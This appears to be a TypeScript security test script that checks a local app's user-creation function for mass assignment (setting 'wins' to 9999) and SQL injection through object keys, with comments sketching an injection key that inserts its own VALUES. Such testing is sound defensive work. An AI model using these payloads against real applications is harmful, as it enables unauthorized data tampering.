
import { initDb, db } from './db/index';
import { createUserModel } from './models/user';

async function run() {
  try {
    await initDb();
    console.log("DB Initialized");

    // 1. Test Mass Assignment (setting 'wins' which should be 0 by default)
    console.log("Attempting Mass Assignment on 'wins'...");
    const maliciousPayload = {
      username: 'hacker_mass_assign_' + Date.now(),
      fullName: 'Hacker',
      email: 'hacker' + Date.now() + '@example.com',
      password: '123',
      wins: 9999 // Maliciously setting wins
    };

    try {
        const user = await createUserModel(maliciousPayload);
        console.log("Created user:", user);
        
        // Verify if wins is 9999
        await new Promise<void>((resolve, reject) => {
            db.get("SELECT wins FROM users WHERE id_user = ?", [user.id_user], (err, row: any) => {
                if (err) reject(err);
                if (row && row.wins === 9999) {
                    console.log("SUCCESS: Mass Assignment Vulnerability confirmed! Wins set to 9999.");
                } else {
                    console.log("FAILED: Mass Assignment did not work (or wins was sanitized). Row:", row);
                }
                resolve();
            });
        });

    } catch (e: any) {
        console.error("Mass assign error:", e.message);
    }

    // 2. Test SQL Injection via key
    console.log("\nAttempting SQL Injection via Key...");
    // We want to see if we can inject SQL. 
    // E.g. key = "username, wins) VALUES ('hacker2', 0); --"
    // This is tricky with placeholders.
    // generated SQL: INSERT INTO users (key, ...) VALUES (?, ...)
    // If key is "username, wins) --"
    // INSERT INTO users (username, wins) --, ...) VALUES ...
    // The rest is commented out. The VALUES part is commented out. So it should fail syntax.
    
    // But if we use it to construct a valid query by injecting our own VALUES?
    // Key: "username) VALUES ('injected', 'injected', 'injected', 0, 0); --"
    // Result: INSERT INTO users (username) VALUES ('injected', 'injected', 'injected', 0, 0); --, other_col) VALUES (?, ?)
    // This looks possible if we position it right.
    
    // Let's try a simple syntax error injection to prove we can alter the query structure.
    const sqlInjectionPayload = {
      "username) --": "value" // This should break the query
    };
    
    try {
        await createUserModel(sqlInjectionPayload);
    } catch (e: any) {
        console.log("Captured expected SQL error:", e.message);
        if (e.message.includes("syntax") || e.message.includes("near")) {
             console.log("SUCCESS: SQL Injection confirmed via syntax error!");
        }
    }

  } catch (err: any) {
    console.error("Global Error:", err);
  } finally {
      process.exit(0);
  }
}

run();
